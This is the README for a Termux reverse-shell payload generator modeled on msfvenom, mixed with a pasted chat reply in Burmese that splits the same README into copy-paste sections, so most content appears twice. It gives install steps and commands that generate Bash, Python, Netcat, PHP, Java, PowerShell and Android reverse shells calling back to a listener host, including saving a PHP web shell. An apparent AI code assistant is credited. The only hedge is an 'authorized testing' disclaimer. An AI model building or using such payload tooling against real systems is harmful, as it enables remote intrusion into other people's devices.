# Termux Toolkit Bundle

[![Version](https://img.shields.io/badge/version-2.2-blue)]()
[![License](https://img.shields.io/badge/license-MIT-green)]()

msfvenom-style payload generator for Termux (Android).

## Install

```bash
git clone https://github.com/Ssudo9325-glitch/termux-toolkit-bundle.git
cd termux-toolkit-bundle
bash install.sh
source ~/.bashrc

# List payloads
tpg -l

# Generate reverse shell
tpg -p cmd/unix/reverse_bash LHOST=192.168.1.10 LPORT=4444

# Save to file
tpg -p php/reverse_php LHOST=192.168.1.10 LPORT=4444 -o shell.php

# Base64 encode
tpg -p cmd/unix/reverse_python LHOST=10.0.0.5 LPORT=8080 -f base64


Payload	Type	
cmd/unix/reverse_bash	Bash reverse shell	
cmd/unix/reverse_python	Python reverse shell	
cmd/unix/reverse_nc	Netcat reverse shell	
php/reverse_php	PHP reverse shell	
java/reverse_java	Java reverse shell	
windows/x64/shell/reverse_tcp	PowerShell reverse shell	
android/reverse_tcp	Android reverse shell	

ဟုတ်ကဲ့၊ README.md အပိုင်း copy-paste လုပ်ရန်။

---

README.md အတွက် အပိုင်း ၃ ခု

အပိုင်း ၁: Header (အပေါ်ဆုံး)

```markdown
# Termux Toolkit Bundle

[![Version](https://img.shields.io/badge/version-2.2-blue)]()
[![License](https://img.shields.io/badge/license-MIT-green)]()

msfvenom-style payload generator for Termux (Android).
```

---

အပိုင်း ၂: Install + Usage (အလယ်)

```markdown
## Install

```bash
git clone https://github.com/Ssudo9325-glitch/termux-toolkit-bundle.git
cd termux-toolkit-bundle
bash install.sh
source ~/.bashrc
```

Usage

```bash
# List payloads
tpg -l

# Generate reverse shell
tpg -p cmd/unix/reverse_bash LHOST=192.168.1.10 LPORT=4444

# Save to file
tpg -p php/reverse_php LHOST=192.168.1.10 LPORT=4444 -o shell.php
```

```

---

### အပိုင်း ၃: Footer (အောက်ဆုံး)

```markdown
## Disclaimer

**Educational and authorized testing only.**

## Author

- **Ssudo9325-glitch** - Creator
- **Kimi** (Moonshot AI) - Code Assistant

## License

MIT License
```

---

Copy-Paste အပြည့်စုံ

```bash
cd ~/termux-toolkit-bundle
nano README.md
```

အောက်က အကုန် paste:

```markdown
# Termux Toolkit Bundle

[![Version](https://img.shields.io/badge/version-2.2-blue)]()
[![License](https://img.shields.io/badge/license-MIT-green)]()

msfvenom-style payload generator for Termux (Android).

## Install

```bash
git clone https://github.com/Ssudo9325-glitch/termux-toolkit-bundle.git
cd termux-toolkit-bundle
bash install.sh
source ~/.bashrc
```

Usage

```bash
# List payloads
tpg -l

# Generate reverse shell
tpg -p cmd/unix/reverse_bash LHOST=192.168.1.10 LPORT=4444

# Save to file
tpg -p php/reverse_php LHOST=192.168.1.10 LPORT=4444 -o shell.php

# Base64 encode
tpg -p cmd/unix/reverse_python LHOST=10.0.0.5 LPORT=8080 -f base64
```

Payloads

Payload	Type	
cmd/unix/reverse_bash	Bash reverse shell	
cmd/unix/reverse_python	Python reverse shell	
cmd/unix/reverse_nc	Netcat reverse shell	
php/reverse_php	PHP reverse shell	
java/reverse_java	Java reverse shell	
windows/x64/shell/reverse_tcp	PowerShell reverse shell	
android/reverse_tcp	Android reverse shell	

Disclaimer

Educational and authorized testing only.

Author

- Ssudo9325-glitch - Creator
- Kimi (Moonshot AI) - Code Assistant

License

MIT License 